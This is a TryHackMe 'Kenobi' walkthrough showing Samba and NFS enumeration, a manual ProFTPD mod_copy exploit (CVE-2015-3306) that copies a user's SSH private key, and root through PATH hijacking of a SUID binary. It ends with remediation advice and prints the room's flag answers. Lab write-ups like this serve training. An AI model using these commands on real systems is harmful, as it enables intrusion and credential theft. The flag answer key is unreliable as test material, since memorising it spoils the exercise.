# 🤖 Kenobi — TryHackMe Walkthrough

> Samba share enumeration → NFS mount discovery → ProFTPD 1.3.5 arbitrary file copy (CVE-2015-3306) → stolen SSH key → PATH variable privilege escalation to root.

![Platform](https://img.shields.io/badge/platform-TryHackMe-red)
![Difficulty](https://img.shields.io/badge/difficulty-Easy-brightgreen)
![Category](https://img.shields.io/badge/category-SMB%20%7C%20NFS%20%7C%20FTP%20%7C%20PrivEsc-blue)
![Tools](https://img.shields.io/badge/tools-Nmap%20%7C%20enum4linux%20%7C%20smbclient%20%7C%20Searchsploit-orange)
[![Read on Medium](https://img.shields.io/badge/Read_the_full_story-Medium-black?logo=medium)](https://medium.com/@vivekvi012/tryhackme-kenobi-full-walkthrough-b1a55912fe88)

📖 **Originally published on Medium:** [TryHackMe: Kenobi — Full Walkthrough](https://medium.com/@vivekvi012/tryhackme-kenobi-full-walkthrough-b1a55912fe88)
This repository is the companion technical writeup, with full command history and screenshots preserved for reference and portfolio purposes.

---

## 📑 Table of Contents

- [Overview](#-overview)
- [Lab Information](https://github.com/RootedByVivek/kenobi-thm-writeup/edit/main/README.md#%EF%B8%8F-lab-information)
- [Tools Used](https://github.com/RootedByVivek/kenobi-thm-writeup/edit/main/README.md#%EF%B8%8F-tools-used)
- [Methodology](#-methodology)
  - [1. Reconnaissance — Nmap](#1-reconnaissance--nmap)
  - [2. Enumerating Samba](#2-enumerating-samba)
  - [3. Finding the NFS Mount](#3-finding-the-nfs-mount)
  - [4. Exploiting ProFTPD 1.3.5](#4-exploiting-proftpd-135)
  - [5. Mounting NFS and Retrieving the Key](#5-mounting-nfs-and-retrieving-the-key)
  - [6. SSH as Kenobi](#6-ssh-as-kenobi)
  - [7. User Flag](#7-user-flag)
  - [8. Finding the Privilege Escalation Vector](#8-finding-the-privilege-escalation-vector)
  - [9. Breaking It via PATH Hijacking](#9-breaking-it-via-path-hijacking)
  - [10. Root Flag](#10-root-flag)
- [Room Questions & Answers](#-room-questions--answers)
- [Attack Chain](#-attack-chain)
- [Findings Summary](#-findings-summary)
- [Remediation](https://github.com/RootedByVivek/kenobi-thm-writeup/edit/main/README.md#%EF%B8%8F-remediation)
- [Disclaimer](https://github.com/RootedByVivek/kenobi-thm-writeup/edit/main/README.md#%EF%B8%8F-disclaimer)

---

## 🧭 Overview

**Kenobi** is a TryHackMe room built around small misconfigurations stacking into a full compromise: an anonymous Samba share leaks operational details, an NFS export becomes a drop point for a stolen SSH key, and a custom SUID binary turns out to be hijackable through nothing more than an unquoted `PATH`.

| | |
|---|---|
| **Room** | [Kenobi — TryHackMe](https://tryhackme.com/room/kenobi) |
| **Target** | `10.48.158.68` (internal lab range) |
| **Attacker host** | Kali Linux |
| **Objective** | Gain initial access, capture `user.txt`, escalate to root, capture `root.txt` |

---

## 🖥️ Lab Information

| Port | Service | Version |
|------|---------|---------|
| 21 | FTP | ProFTPD 1.3.5 |
| 22 | SSH | OpenSSH 8.2p1 (Ubuntu) |
| 80 | HTTP | Apache httpd 2.4.41 (Ubuntu) |
| 111 | rpcbind | 2-4 (RPC #100000) |
| 139 / 445 | SMB | Samba smbd 4 |
| 2049 | NFS | nfs_acl 3 |

---

## 🛠️ Tools Used

- `nmap` — service/version discovery
- `enum4linux` / `smbclient` — SMB enumeration and share access
- `showmount` — NFS export discovery
- `searchsploit` — public exploit research
- `netcat` — manual FTP exploitation
- `mount` — NFS mounting
- `strings` / `find` — SUID binary analysis

---

## 🔬 Methodology

### 1. Reconnaissance — Nmap

```bash
nmap -A 10.48.158.68 --min-rate 1000
```

![Nmap scan results](screenshots/01-nmap-scan.png)

**Result:** Seven open ports — FTP (ProFTPD 1.3.5), SSH, HTTP, rpcbind, Samba (x2), and NFS.

A quick look at the web server on port 80 didn't turn up much beyond the default install:

![Browsing to the target's web server](screenshots/02-browser-target-ip.png)

The real leads were Samba and NFS.

---

### 2. Enumerating Samba

```bash
enum4linux 10.48.158.68
```

![enum4linux target and workgroup info](screenshots/03-enum4linux-target-info.png)

Confirmed the workgroup (`WORKGROUP`) and, more usefully, the machine's hostname via NetBIOS: **KENOBI**.

![enum4linux share enumeration](screenshots/04-enum4linux-shares.png)

Three shares were found — `print$`, `IPC$`, and, most interestingly, one named **`anonymous`**, which mapped with no credentials required.

Connecting directly:

```bash
smbclient //10.48.158.68/anonymous
```

![smbclient listing and downloading log.txt](screenshots/05-smbclient-anonymous-share.png)

A single file, `log.txt`, was sitting in the share.

```bash
cat log.txt
```

![Contents of log.txt](screenshots/06-log-txt-contents.png)

This file turned out to be gold — it logged the generation of an SSH key pair for a user called **`kenobi`**, plus the full default **ProFTPD** configuration, including the exact version in use.

---

### 3. Finding the NFS Mount

With port 111 (rpcbind) open, the next step was checking what was actually being exported over NFS:

```bash
showmount -e 10.48.158.68
```

![showmount NFS export list](screenshots/07-showmount-nfs-export.png)

```
Export list for 10.48.158.68:
/var *
```

An exported mount at `/var`, world-accessible — a detail that becomes critical two steps from now.

---

### 4. Exploiting ProFTPD 1.3.5

`log.txt` already confirmed the FTP server was ProFTPD, so exploit research came next:

```bash
searchsploit ProFTPD 1.3.5
```

![searchsploit results for ProFTPD 1.3.5](screenshots/08-searchsploit-proftpd.png)

Four results came back, including entries built around the `mod_copy` module.

```bash
searchsploit -m 36742
```

![Copying the exploit details locally](screenshots/09-searchsploit-copy-exploit.png)

```bash
cat 36742.txt
```

![Exploit details — CVE-2015-3306](screenshots/10-exploit-details-cve.png)

**Vulnerability confirmed:** CVE-2015-3306 — an unauthenticated file-copy flaw in `mod_copy`'s `SITE CPFR` / `SITE CPTO` commands.

Rather than running a script, the exploit was carried out manually with netcat, copying Kenobi's private key into the NFS-exported `/var/tmp` directory:

```bash
nc 10.48.158.68 21
SITE CPFR /home/kenobi/.ssh/id_rsa
SITE CPTO /var/tmp/id_rsa
```

![Manually copying id_rsa via SITE CPFR/CPTO](screenshots/11-nc-site-cpfr-cpto.png)

`250 Copy successful` — Kenobi's private key was now sitting inside the NFS share identified in Step 3.

---

### 5. Mounting NFS and Retrieving the Key

```bash
cd /tmp
mkdir 1
mount 10.48.158.68:/var /tmp/1
```

![Mounting the NFS /var export locally](screenshots/12-mount-nfs-var.png)

```bash
cd 1/tmp
ls
```

![Listing the mounted /var/tmp directory — id_rsa present](screenshots/13-nfs-mount-id-rsa.png)

The key was right there. Copying it out and locking down permissions:

```bash
cp id_rsa /home/kali/Downloads
cd /home/kali/Downloads
chmod 400 id_rsa
```

![Copying id_rsa out and setting correct permissions](screenshots/14-copy-chmod-id-rsa.png)

---

### 6. SSH as Kenobi

```bash
ssh -i id_rsa kenobi@10.48.158.68
```

![SSH login as kenobi using the stolen key](screenshots/15-ssh-login-kenobi.png)

✅ Shell access confirmed, no passphrase required.

---

### 7. User Flag

```bash
ls
cat user.txt
```

![user.txt flag](screenshots/16-user-flag.png)

```
d0b0f3f53b6caa532a83915e19224899
```

---

### 8. Finding the Privilege Escalation Vector

```bash
find / -perm -u=s 2>/dev/null
```

![SUID binaries on the system](screenshots/17-suid-binaries.png)

Buried among the usual suspects (`passwd`, `sudo`, `su`) was one binary that didn't belong: **`/usr/bin/menu`**.

Running it:

```bash
/usr/bin/menu
```

![Running /usr/bin/menu](screenshots/18-menu-binary-options.png)

```
1. status check
2. kernel version
3. ifconfig
```

---

### 9. Breaking It via PATH Hijacking

```bash
strings /usr/bin/menu
```

![strings output revealing unqualified commands](screenshots/19-strings-menu-binary.png)

The binary calls `curl -I localhost`, `uname -r`, and `ifconfig` — all **without full paths**. Since it runs with the SUID bit set, this is a textbook PATH variable hijack: plant a fake `curl` earlier in the `PATH`, and the SUID binary executes it as root instead.

```bash
cd /tmp
echo /bin/bash > curl
chmod 777 curl
export PATH=/tmp:$PATH
/usr/bin/menu
```

![Hijacking PATH and spawning a root shell](screenshots/20-path-hijack-root-shell.png)

Selecting option 1 (`status check`) triggered the fake `curl` — dropping straight into a root shell.

---

### 10. Root Flag

```bash
cd /root
ls
cat root.txt
```

![root.txt flag](screenshots/21-root-flag.png)

```
177b3cd8562289f37382721c28381f02
```

---

## ❓ Room Questions & Answers

| # | Question | Answer |
|---|----------|--------|
| 1 | Scan the machine with nmap, how many ports are open? | `7` |
| 2 | What port is FTP running on? | `21` |
| 3 | What is the hostname of the target? | `kenobi` |
| 4 | What share sticks out as unusual compared to the rest? | `anonymous` |
| 5 | What mount can we see? (NFS) | `/var` |
| 6 | How many exploits are there for the ProFTPd running? | `4` |
| 7 | What is Kenobi's user flag (/home/kenobi/user.txt)? | `d0b0f3f53b6caa532a83915e19224899` |
| 8 | What file looks particularly out of the ordinary? | `/usr/bin/menu` |
| 9 | Run the binary, how many options appear? | `3` |
| 10 | What is the root flag (/root/root.txt)? | `177b3cd8562289f37382721c28381f02` |

---

## 🔗 Attack Chain

```mermaid
flowchart TD
    A["Nmap scan"] -->|FTP 21, SSH 22, HTTP 80, rpcbind 111, SMB 139/445, NFS 2049| B["enum4linux + smbclient"]
    B -->|anonymous share| C["log.txt leaks kenobi's SSH keygen + ProFTPD config"]
    C --> D["showmount -e reveals /var NFS export"]
    D -->|CVE-2015-3306 mod_copy| E["id_rsa copied to /var/tmp via SITE CPFR/CPTO"]
    E -->|mount NFS /var locally| F["Retrieve id_rsa"]
    F -->|SSH as kenobi| G["user.txt captured"]
    G -->|find -perm -u=s| H["/usr/bin/menu SUID binary found"]
    H -->|strings reveals unqualified curl/uname/ifconfig| I["PATH hijack: fake curl"]
    I --> J["Root shell"]
    J --> K["root.txt captured"]
```

---

## 📋 Findings Summary

| # | Finding | Severity | Root Cause |
|---|---------|----------|------------|
| 1 | Anonymous SMB share exposes sensitive operational log | High | Misconfigured Samba share permissions |
| 2 | World-readable NFS export of `/var` | High | Overly permissive NFS export configuration (`*` wildcard) |
| 3 | ProFTPD 1.3.5 vulnerable to unauthenticated arbitrary file copy | Critical | Unpatched software, CVE-2015-3306 |
| 4 | SUID binary (`/usr/bin/menu`) calls unqualified system commands | Critical | Insecure coding practice — no absolute paths used for subprocess calls |

---

## 🛡️ Remediation

- **Lock down Samba shares.** Disable anonymous/guest access, and audit what each share actually exposes — a stray log file cost the entire chain here.
- **Restrict NFS exports to specific hosts**, never a wildcard (`*`), and avoid exporting sensitive directories like `/var` entirely where possible.
- **Patch ProFTPD** past 1.3.5, or migrate to actively maintained FTP software — CVE-2015-3306 has been public for close to a decade.
- **Use absolute paths in SUID binaries.** Any custom SUID program that shells out to `curl`, `uname`, `ifconfig`, or similar must call them by full path (`/usr/bin/curl`) to prevent PATH-hijacking.

---

## ⚠️ Disclaimer

This walkthrough documents activity performed against a **deliberately vulnerable TryHackMe lab machine** for educational purposes only. None of the techniques described here should be used against systems you do not own or do not have explicit written authorization to test.

---

## 👤 Author

**Vivek Kumar Singh**
📖 Full narrative writeup: [Medium — TryHackMe: Kenobi Full Walkthrough](https://medium.com/@vivekvi012/tryhackme-kenobi-full-walkthrough-b1a55912fe88)

---

*If this walkthrough helped you, consider ⭐ starring the repo.*
